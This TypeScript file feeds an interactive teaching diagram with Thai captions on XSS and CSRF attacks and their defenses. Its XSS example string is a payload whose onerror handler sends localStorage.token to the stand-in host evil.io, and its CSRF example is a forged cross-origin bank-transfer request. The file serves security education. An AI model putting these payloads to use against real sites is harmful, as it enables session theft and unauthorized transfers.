import type { StudioSimOutput } from '@/components/diorama/InteractiveDioramaStudio';

export type XssCsrfMode = 'xss_attack' | 'csrf_attack' | 'xss_defense' | 'csrf_defense';

export interface XssCsrfSimParams {
  mode: XssCsrfMode;
  sliderValue: number;
  toggleOn: boolean;
  stepIdx?: number;
}

export function simulateXssCsrf({
  mode,
  toggleOn: defenseFlagsOn,
}: XssCsrfSimParams): StudioSimOutput {
  switch (mode) {
    case 'xss_attack': {
      const tokenStolen = !defenseFlagsOn;
      return {
        scene: {
          viewBox: [38, 30, 730, 390],
          ariaLabel: 'แผนภาพการโจมตี XSS ที่แฮกเกอร์ฝังสคริปต์ลงในเว็บเราจนเบราว์เซอร์เหยื่อรันให้',
          nodes: [
            {
              id: 'attacker',
              x: 130,
              y: 230,
              kind: 'doc',
              color: 'rose',
              label: 'คอมเมนต์ฝัง <script>',
              sublabel: 'เก็บไว้ในเว็บเราเอง',
              badge: 'ฉีด JS แปลกปลอม',
              badgeTone: 'fault',
              metaSlots: ['<script>', 'STEAL()'],
              visible: true,
              fault: true,
            },
            {
              id: 'browser',
              x: 405,
              y: 230,
              kind: 'laptop',
              color: tokenStolen ? 'rose' : 'amber',
              label: 'เบราว์เซอร์ของเหยื่อ',
              sublabel: tokenStolen ? 'เชื่อใจเว็บเรา → รันสคริปต์!' : 'CSP/HttpOnly ช่วยลดแผล',
              badge: tokenStolen ? 'อ่าน Cookie/Storage!' : 'จำกัดความเสียหาย',
              badgeTone: tokenStolen ? 'fault' : 'amber',
              visible: true,
              fault: tokenStolen,
            },
            {
              id: 'evil',
              x: 665,
              y: 230,
              kind: 'server',
              color: tokenStolen ? 'rose' : 'slate',
              label: 'เซิร์ฟเวอร์แฮกเกอร์',
              sublabel: tokenStolen ? 'ได้ Session / JWT ไปเลย!' : 'ขโมย HttpOnly Cookie ไม่ได้',
              badge: tokenStolen ? 'ยึดบัญชีเหยื่อ!' : 'ติดเกราะชั้นสอง',
              badgeTone: tokenStolen ? 'fault' : 'amber',
              visible: true,
              fault: tokenStolen,
              dimmed: !tokenStolen,
            },
          ],
          links: [
            {
              id: 'a-to-b',
              from: { x: 192, y: 230 },
              to: { x: 342, y: 230 },
              visible: true,
              color: 'rose',
              label: 'HTML ไม่ Escape',
              labelTone: 'fault',
              fault: true,
              packet: { mode: 'forward', outboundColor: '#fb7185' },
            },
            {
              id: 'b-to-e',
              from: { x: 468, y: 230 },
              to: { x: 602, y: 230 },
              visible: true,
              color: tokenStolen ? 'rose' : 'amber',
              dashed: !tokenStolen,
              label: tokenStolen ? 'แอบส่ง Token ออกไป' : 'อ่าน Cookie ไม่ได้',
              labelTone: tokenStolen ? 'fault' : 'amber',
              fault: tokenStolen,
              packet: { mode: tokenStolen ? 'forward' : 'none', outboundColor: '#fb7185' },
            },
          ],
          annotations: [
            {
              id: 'xss-summary',
              x: 405,
              y: 92,
              text: 'XSS = เหยื่อ "เชื่อใจเว็บเรา" → แต่เว็บเราดันเผลอรันสคริปต์ของแฮกเกอร์ให้!',
              tone: 'fault',
              visible: true,
            },
          ],
        },
        hud: [
          { label: 'รูปแบบโจมตี', value: 'XSS', tone: 'fault' },
          { label: 'ฝั่งถูกหลอก', value: 'เบราว์เซอร์เหยื่อ', tone: 'fault' },
          { label: 'HttpOnly+CSP', value: defenseFlagsOn ? 'เปิด (ช่วยผ่อน)' : 'ปิด (รั่วหมด)', tone: defenseFlagsOn ? 'warn' : 'fault' },
          { label: 'Token/Cookie', value: tokenStolen ? 'โดนขโมย!' : 'ยังอยู่ในกล่อง', tone: tokenStolen ? 'fault' : 'warn' },
        ],
        captionTh: tokenStolen
          ? 'XSS (Cross-Site Scripting): เอาข้อความผู้ใช้ไปยัดใน innerHTML ตรงๆ สคริปต์แฮกเกอร์จึงรันใน Origin ของเว็บเราและดูด localStorage/Cookie ออกไปได้!'
          : 'แม้เปิด HttpOnly+CSP จะช่วยกันการขโมย Cookie และบล็อก inline script แต่ด่านแรกสุดที่ต้องแก้คือห้ามเรนเดอร์ HTML ดิบโดยไม่ Escape!',
        codeSnippet: {
          language: 'ts',
          caption: '❌ อันตราย: ยัดข้อความผู้ใช้เข้า innerHTML หรือ dangerouslySetInnerHTML ตรงๆ',
          code: `// ❌ ถ้า comment = "<img src=x onerror='fetch(\\"https://evil.io?t=\\"+localStorage.token)'>"
commentBox.innerHTML = userComment; // เบราว์เซอร์รัน JS แฮกเกอร์ทันที!`,
        },
      };
    }

    case 'csrf_attack': {
      return {
        scene: {
          viewBox: [38, 30, 730, 390],
          ariaLabel: 'แผนภาพการโจมตี CSRF ที่เว็บปลอมหลอกให้เบราว์เซอร์เหยื่อยิงคำสั่งพร้อมแนบ Cookie ไปยังเว็บธนาคาร',
          nodes: [
            {
              id: 'evil-site',
              x: 130,
              y: 230,
              kind: 'doc',
              color: 'rose',
              label: 'เว็บแจกของรางวัลปลอม',
              sublabel: 'evil.com (ซ่อนฟอร์ม POST)',
              badge: 'แอบยิงข้ามเว็บ',
              badgeTone: 'fault',
              metaSlots: ['<form>', 'SUBMIT'],
              visible: true,
              fault: true,
            },
            {
              id: 'browser',
              x: 405,
              y: 230,
              kind: 'laptop',
              color: 'amber',
              label: 'เบราว์เซอร์ของเหยื่อ',
              sublabel: 'แนบ Session Cookie ให้อัตโนมัติ!',
              badge: 'SameSite=None!',
              badgeTone: 'fault',
              visible: true,
              fault: true,
            },
            {
              id: 'bank',
              x: 665,
              y: 230,
              kind: 'server',
              color: 'rose',
              label: 'เว็บธนาคารของเรา',
              sublabel: 'เห็น Cookie ถูก → โอนเงินเลย!',
              badge: 'เชื่อใจเบราว์เซอร์!',
              badgeTone: 'fault',
              visible: true,
              fault: true,
            },
          ],
          links: [
            {
              id: 'e-to-b',
              from: { x: 192, y: 230 },
              to: { x: 342, y: 230 },
              visible: true,
              color: 'rose',
              label: 'สั่ง POST /transfer',
              labelTone: 'fault',
              fault: true,
              packet: { mode: 'forward', outboundColor: '#fb7185' },
            },
            {
              id: 'b-to-bank',
              from: { x: 468, y: 230 },
              to: { x: 602, y: 230 },
              visible: true,
              color: 'rose',
              label: '+ แนบ Cookie อัตโนมัติ',
              labelTone: 'fault',
              fault: true,
              packet: { mode: 'forward', outboundColor: '#fb7185' },
            },
          ],
          annotations: [
            {
              id: 'csrf-summary',
              x: 405,
              y: 92,
              text: 'CSRF = เว็บเรา "เชื่อใจเบราว์เซอร์เหยื่อ" → แฮกเกอร์ไม่ต้องรัน JS ในเว็บเรา แค่หลอกให้ยิงคำขอ!',
              tone: 'fault',
              visible: true,
            },
          ],
        },
        hud: [
          { label: 'รูปแบบโจมตี', value: 'CSRF', tone: 'fault' },
          { label: 'ฝั่งถูกหลอก', value: 'เซิร์ฟเวอร์เรา', tone: 'fault' },
          { label: 'แนบ Cookie', value: 'อัตโนมัติ!', tone: 'fault' },
          { label: 'HttpOnly', value: 'กันไม่ได้!', tone: 'fault' },
        ],
        captionTh:
          'CSRF (Cross-Site Request Forgery): เหยื่อแค่เผลอเปิดเว็บปลอมตอนล็อกอินค้างไว้ เว็บปลอมสั่งยิง POST มาเว็บเราพร้อมเบราว์เซอร์แนบ Cookie ให้เอง — HttpOnly กัน CSRF ไม่ได้!',
        codeSnippet: {
          language: 'http',
          caption: '❌ ตัวอย่างคำขอ CSRF ที่เว็บปลอมสั่งยิงข้าม Origin แล้วเบราว์เซอร์แนบ Cookie ให้เอง',
          code: `POST /api/transfer HTTP/1.1
Host: mybank.example
Origin: https://evil-promo.example
Cookie: session_id=abc123   <-- เบราว์เซอร์แนบให้อัตโนมัติ!
Content-Type: application/x-www-form-urlencoded

to=attacker&amount=50000`,
        },
      };
    }

    case 'xss_defense': {
      return {
        scene: {
          viewBox: [38, 30, 730, 390],
          ariaLabel: 'แผนภาพ Defense-in-Depth ป้องกัน XSS ด้วย Output Escaping, CSP และ HttpOnly Cookie',
          nodes: [
            {
              id: 'input',
              x: 130,
              y: 230,
              kind: 'doc',
              color: 'amber',
              label: 'ข้อความมี <script>',
              sublabel: 'แปลงเป็น &lt;script&gt;',
              badge: 'Output Escaping',
              badgeTone: 'teal',
              metaSlots: ['&lt;scr', 'TEXT'],
              visible: true,
            },
            {
              id: 'shield',
              x: 405,
              y: 230,
              kind: 'shield',
              color: 'teal',
              label: 'เกราะ 3 ชั้นกัน XSS',
              sublabel: 'Escape + CSP + HttpOnly',
              badge: 'Defense-in-Depth',
              badgeTone: 'teal',
              visible: true,
              highlight: true,
            },
            {
              id: 'browser',
              x: 665,
              y: 230,
              kind: 'laptop',
              color: 'emerald',
              label: 'เบราว์เซอร์ปลอดภัย',
              sublabel: 'โชว์เป็นตัวอักษร ไม่รัน JS',
              badge: 'สคริปต์ถูกบล็อก!',
              badgeTone: 'teal',
              visible: true,
            },
          ],
          links: [
            {
              id: 'i-to-s',
              from: { x: 192, y: 230 },
              to: { x: 342, y: 230 },
              visible: true,
              color: 'teal',
              label: 'textContent / DOMPurify',
              labelTone: 'teal',
              packet: { mode: 'forward', outboundColor: '#2dd4bf' },
            },
            {
              id: 's-to-b',
              from: { x: 468, y: 230 },
              to: { x: 602, y: 230 },
              visible: true,
              color: 'emerald',
              label: 'CSP บล็อก Inline + HttpOnly',
              labelTone: 'teal',
              packet: { mode: 'forward', outboundColor: '#34d399' },
            },
          ],
          annotations: [
            {
              id: 'xss-def-note',
              x: 405,
              y: 92,
              text: '3 ชั้นกัน XSS: 1) Escape/textContent 2) Strict CSP บล็อกสคริปต์เถื่อน 3) เก็บ Session ใน HttpOnly Cookie',
              tone: 'teal',
              visible: true,
            },
          ],
        },
        hud: [
          { label: 'ชั้นที่ 1', value: 'Escape/Sanitize', tone: 'hit' },
          { label: 'ชั้นที่ 2', value: 'Strict CSP', tone: 'hit' },
          { label: 'ชั้นที่ 3', value: 'HttpOnly Cookie', tone: 'hit' },
          { label: 'กัน XSS', value: 'ปิดขาด!', tone: 'hit' },
        ],
        captionTh:
          'กัน XSS แบบ Defense-in-Depth: ใช้ textContent/Auto-escape ของเฟรมเวิร์กเป็นหลัก (หรือ DOMPurify ถ้าต้องรับ HTML), เสริม CSP บล็อก inline script และเก็บ Session ใน HttpOnly Cookie!',
        codeSnippet: {
          language: 'http',
          caption: '✅ เกราะป้องกัน XSS: CSP Header + HttpOnly Cookie (ไม่เก็บ Token ใน localStorage)',
          code: `Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-rAnd0m'; object-src 'none'
Set-Cookie: sid=xyz; HttpOnly; Secure; SameSite=Lax; Path=/`,
        },
      };
    }

    case 'csrf_defense': {
      return {
        scene: {
          viewBox: [38, 30, 730, 390],
          ariaLabel: 'แผนภาพการป้องกัน CSRF ด้วย SameSite Cookie และ Anti-CSRF Token พร้อมตรวจ Origin',
          nodes: [
            {
              id: 'evil',
              x: 130,
              y: 230,
              kind: 'doc',
              color: 'amber',
              label: 'เว็บปลอม evil.com',
              sublabel: 'ยิง POST ข้าม Origin',
              badge: 'ไม่มี CSRF Token',
              badgeTone: 'amber',
              metaSlots: ['NO-TOK', 'CROSS'],
              visible: true,
            },
            {
              id: 'shield',
              x: 405,
              y: 230,
              kind: 'shield',
              color: 'teal',
              label: 'SameSite + CSRF Token',
              sublabel: 'ไม่แนบ Cookie + ตรวจ Origin',
              badge: 'ปฏิเสธ 403 ทันที!',
              badgeTone: 'teal',
              visible: true,
              highlight: true,
            },
            {
              id: 'bank',
              x: 665,
              y: 230,
              kind: 'server',
              color: 'emerald',
              label: 'เว็บธนาคารของเรา',
              sublabel: 'ยอดเงินปลอดภัย 100%',
              badge: 'กัน CSRF สำเร็จ',
              badgeTone: 'teal',
              visible: true,
            },
          ],
          links: [
            {
              id: 'e-to-s',
              from: { x: 192, y: 230 },
              to: { x: 342, y: 230 },
              visible: true,
              color: 'amber',
              label: 'POST ข้ามเว็บ',
              labelTone: 'amber',
              packet: { mode: 'forward', outboundColor: '#fbbf24' },
            },
            {
              id: 's-to-b',
              from: { x: 468, y: 230 },
              to: { x: 602, y: 230 },
              visible: true,
              color: 'teal',
              dashed: true,
              label: 'บล็อกคำขอปลอม (403)',
              labelTone: 'teal',
              packet: { mode: 'none' },
            },
          ],
          annotations: [
            {
              id: 'csrf-def-note',
              x: 405,
              y: 92,
              text: 'กัน CSRF: ตั้ง Cookie SameSite=Lax/Strict + แนบ Anti-CSRF Token + เช็ก Origin Header ฝั่งเซิร์ฟเวอร์',
              tone: 'teal',
              visible: true,
            },
          ],
        },
        hud: [
          { label: 'Cookie Flag', value: 'SameSite=Lax', tone: 'hit' },
          { label: 'CSRF Token', value: 'ตรวจตรงกัน', tone: 'hit' },
          { label: 'Origin Check', value: 'ตรงเว็บเรา', tone: 'hit' },
          { label: 'คำขอปลอม', value: 'โดน 403!', tone: 'hit' },
        ],
        captionTh:
          'กัน CSRF: ตั้ง SameSite=Lax (หรือ Strict) เพื่อไม่ให้เบราว์เซอร์ส่ง Cookie ข้ามเว็บตอน POST พร้อมเสริม Anti-CSRF Token ที่เว็บอื่นอ่านค่าไปแนบไม่ได้ และตรวจ Origin/Fetch-Metadata!',
        codeSnippet: {
          language: 'ts',
          caption: '✅ เกราะป้องกัน CSRF: SameSite Cookie + ตรวจ Origin + Anti-CSRF Token',
          code: `// 1) ตั้ง Cookie: Set-Cookie: sid=...; HttpOnly; Secure; SameSite=Lax
// 2) ฝั่ง Server ตรวจ Origin + Anti-CSRF Token สำหรับทุก POST/PUT/DELETE
if (req.headers.origin !== 'https://app.example.com') return res.status(403).end();
if (!timingSafeEqual(req.headers['x-csrf-token'], session.csrfToken)) {
  return res.status(403).json({ error: 'invalid_csrf_token' });
}`,
        },
      };
    }
  }
}
